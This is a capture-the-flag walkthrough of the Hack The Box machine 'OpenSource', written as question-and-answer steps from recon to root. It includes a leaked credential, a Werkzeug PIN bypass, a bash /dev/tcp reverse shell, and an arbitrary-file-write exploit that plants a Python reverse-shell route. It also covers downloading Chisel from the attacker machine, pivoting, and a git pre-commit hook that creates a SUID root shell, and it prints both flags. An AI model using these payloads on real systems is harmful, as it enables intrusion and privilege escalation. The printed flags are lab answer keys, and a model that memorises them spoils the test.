# 🐧 OpenSource — HTB

![OS](https://img.shields.io/badge/OS-Linux-FCC624?style=flat-square&logo=linux&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=flat-square)
![Platform](https://img.shields.io/badge/HackTheBox-Machine-9FEF00?style=flat-square&logo=hackthebox&logoColor=black)

> **TL;DR** — A **Flask** file-sharing app on port 80 serves its own source as a downloadable `.git` repo. `git log` leaks a `.vscode/settings.json` with `dev01`'s password in an `http.proxy` URL. The upload handler builds its save path with **`os.path.join()`** on a user-controlled filename, so an **absolute-path upload** (filename starting with `/`) overwrites `app/app/views.py` with a reverse-shell route — RCE inside a Docker container as `root`. Pivoting with **Chisel** reaches an internal **Gitea** on `172.17.0.1:3000`; a `home-backup` repo holds `dev01`'s **private SSH key** → user. Finally, a root cron runs **`git-sync`**, auto-committing `/home/dev01` every minute, so a planted **Git `pre-commit` hook** runs as root and drops a SUID `bash` → **root**.

**Tags:** `Flask` · `Werkzeug debugger` · `exposed .git` · `git log` · `credential leak` · `path traversal` · `os.path.join` · `arbitrary file write` · `RCE` · `Docker` · `pivoting` · `chisel` · `Gitea` · `SSH key` · `cron` · `git pre-commit hook` · `SUID` · `privilege escalation`

---

## 1. How many TCP ports are open on the remote host?

Start with a full-range service scan:

```bash
nmap -sV -p- 10.129.227.140
```

```
PORT     STATE    SERVICE VERSION
22/tcp   open     ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
80/tcp   open     http    Werkzeug httpd 2.1.2 (Python 3.10.3)
3000/tcp filtered ppp
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

SSH and a Werkzeug/Flask web app are open; `3000/tcp` shows up as **filtered** (worth remembering later).

> **Answer:** `2`

## 2. What is the name of the file sharing service being advertised on the website?

The landing page advertises the app by name:

![OpenSource landing page advertising the Upcloud file-sharing service](image.png)

> **Answer:** `Upcloud`

## 3. In which sub-directory are the files uploaded through the upload file functionality?

Uploading a test file returns a link to retrieve it, which reveals the storage path:

![Success page returning an /uploads/ link to the uploaded file](image-1.png)

> **Answer:** `/uploads`

## 4. What is the command for checking the commit history of a git repository using the git command-line utility?

The site offers its own source as a download, and the archive includes a `.git` directory — so the full commit history is available locally.

> **Answer:** `log`

## 5. What is the password for user 'dev01'?

Running `git log` and walking the commits turns up a `.vscode/settings.json` that was committed by mistake. It stores `dev01`'s credentials inside an `http.proxy` URL:

```diff
diff --git a/app/.vscode/settings.json b/app/.vscode/settings.json
new file mode 100644
index 0000000..5975e3f
--- /dev/null
+++ b/app/.vscode/settings.json
@@ -0,0 +1,5 @@
+{
+  "python.pythonPath": "/home/dev01/.virtualenvs/flask-app-b5GscEs_/bin/python",
+  "http.proxy": "http://dev01:Soulless_Developer#2022@10.10.10.128:5187/",
+  "http.proxyStrictSSL": false
+}
```

> **Answer:** `Soulless_Developer#2022`

## 6. What is the full path to the Python file that contains the code for the file upload functionality?

Reading through the source, the upload logic lives in the app's views module:

> **Answer:** `/app/app/views.py`

## 7. Inside the `upload_file` function, which built-in Python function is used in an insecure way that allows uploading files to any arbitrary location?

`os.path.join()` blindly combines the base upload path with the user-controlled filename, with no check for `../` sequences — a classic path-traversal/arbitrary-write bug that lets an attacker escape the `uploads` folder.

> **Answer:** `os.path.join`

## 8. How many interfaces can be seen in the output of the `ifconfig` command on the remote host?

### The intended-looking path: Werkzeug debugger

Uploading an image triggers a stack trace, revealing the **Werkzeug debugger** is enabled. Its interactive console (also at `/console`) is locked behind a PIN:

![Werkzeug debugger stack trace with the locked console](image-2.png)

The PIN gate has a [known client-side bypass](https://medium.com/@sharmaaakas16/werkzeug-debugger-authentication-bypass-via-client-side-response-manipulation-d0f5a97b90f7): submit any PIN, intercept the response, and flip `auth:false` to `auth:true` — the PIN prompt disappears and the console unlocks.

![Intercepted PIN response](image-3.png)
![auth flag flipped to true](image-4.png)
![Unlocked debugger console](image-5.png)

The console executes Python in the app's context, so a reverse shell *should* work:

```bash
# listener
nc -lvnp 4444
# in the console
__import__('os').system('bash -c "bash -i >& /dev/tcp/10.10.14.229/4444 0>&1"')
```

In practice this went nowhere, so I fell back on the file-write bug from Q7.

### The reliable path: arbitrary file write → RCE

The plan is to overwrite `/app/app/views.py` with my own version that adds a reverse-shell route:

```python
import os

from app.utils import get_file_name
from flask import render_template, request, send_file

from app import app


@app.route('/', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        f = request.files['file']
        file_name = get_file_name(f.filename)
        file_path = os.path.join(os.getcwd(), "public", "uploads", file_name)
        f.save(file_path)
        return render_template('success.html', file_url=request.host_url + "uploads/" + file_name)
    return render_template('upload.html')


@app.route('/uploads/<path:path>')
def send_report(path):
    path = get_file_name(path)
    return send_file(os.path.join(os.getcwd(), "public", "uploads", path))


@app.route('/pwn')
def pwn():
    import socket, pty
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("10.10.14.229", 4444))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    pty.spawn("sh")
    return "done"
```

**Why an absolute path works:** `get_file_name()` strips `../` sequences but leaves a leading `/` intact, so an absolute filename passes the filter unchanged. When `os.path.join(os.getcwd(), "public", "uploads", file_name)` receives an absolute path, Python discards every component before it — the `public/uploads` prefix is dropped and the file is written to the absolute location.

Upload a file normally, intercept the request in Burp, and change the filename to `/app/app/views.py`:

![Burp request with the upload filename rewritten to /app/app/views.py](image-6.png)

Start the listener, browse to `http://10.129.227.140/pwn`, and catch the shell. Stabilise it:

```bash
python3 -c 'import pty;pty.spawn("sh")'
# Ctrl+Z
stty raw -echo; fg
# Enter, Enter
export TERM=xterm
```

![Stabilised reverse shell inside the container](image-7.png)

Then run `ifconfig`:

```
eth0      Link encap:Ethernet  HWaddr 02:42:AC:11:00:07
          inet addr:172.17.0.7  Bcast:172.17.255.255  Mask:255.255.0.0
          ...
lo        Link encap:Local Loopback
          inet addr:127.0.0.1  Mask:255.0.0.0
          ...
```

Two interfaces: `eth0` and `lo`. The `172.17.0.x` address confirms this is a Docker container.

> **Answer:** `2`

## 9. What is the IP address of the host of the Docker container?

With default Docker bridge networking the host takes the first address of the `172.17.0.0/16` subnet.

> **Answer:** `172.17.0.1`

## 10. Which open port on the internal network of the remote host is running the HTTP service?

Recall the `3000/tcp filtered` port from the initial scan — it's reachable from inside the container but not from outside. The container has no `curl`, `nmap`, or working `/dev/tcp`, so confirm the port with a Python one-liner:

```bash
python3 -c "import socket; s=socket.socket(); s.settimeout(2); print(s.connect_ex(('172.17.0.1', 3000)))"
```

A return value of `0` means the port is open:

```
0
```

> **Answer:** `3000`

## 11. Which service is running on the above internal port?

The port is only reachable from the container, so tunnel it back with **Chisel**. First stage the binary onto the victim via a simple HTTP server:

```bash
# my machine
python3 -m http.server 8000

# victim
python3 -c "import urllib.request; urllib.request.urlretrieve('http://10.10.14.229:8000/chisel','/tmp/chisel')"
chmod +x /tmp/chisel
```

Then set up the reverse tunnel:

```bash
# my machine
chisel server -p 8001 --reverse

# victim
/tmp/chisel client 10.10.14.229:8001 R:3000:172.17.0.1:3000
```

Browsing to `http://127.0.0.1:3000` reveals a **Gitea** instance:

![Gitea login page tunnelled from the internal network](image-8.png)

> **Answer:** `gitea`

## 12. Submit the flag located in the dev01 user's home directory.

Log into Gitea with `dev01`'s credentials (from Q5) and browse the repositories. The `home-backup` repo contains a `.ssh` directory with `dev01`'s **private key**. Download it and SSH in:

```bash
chmod 600 id_rsa
ssh -i id_rsa dev01@10.129.227.140
cat user.txt
```

> **Answer:** `eca14027965edb7adbf26212af58c082`

## 13. Which file is being executed as a cron job? (full path)

Upload and run **pspy** to watch background processes. Every minute a root cron fires:

```
CMD: UID=0  PID=14216  | /bin/sh -c /usr/local/bin/git-sync
CMD: UID=0  PID=14213  | /usr/sbin/CRON -f
```

> **Answer:** `/usr/local/bin/git-sync`

## 14. Submit the flag located in root's home directory.

`git-sync` auto-commits everything in `/home/dev01` every minute **as root**. Git runs any `pre-commit` hook in the repo on every commit — and since root is the one committing, the hook runs with root's privileges. Plant a hook that copies `bash` and sets the SUID bit:

```bash
cd /home/dev01
git init                    # if the repo doesn't already exist
mkdir -p .git/hooks
cat > .git/hooks/pre-commit << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chmod 4777 /tmp/rootshell
EOF
chmod +x .git/hooks/pre-commit
```

Wait for the next cron run, then launch the SUID copy with `-p` to keep root's effective UID:

```bash
/tmp/rootshell -p
cat /root/root.txt
```

> **Answer:** `16cf401e8e67be4c7dd1fb75ddb4b3d1`

---

## 🏁 Flags

| Flag | Value |
|---|---|
| **User** (`/home/dev01/user.txt`) | `eca14027965edb7adbf26212af58c082` |
| **Root** (`/root/root.txt`) | `16cf401e8e67be4c7dd1fb75ddb4b3d1` |
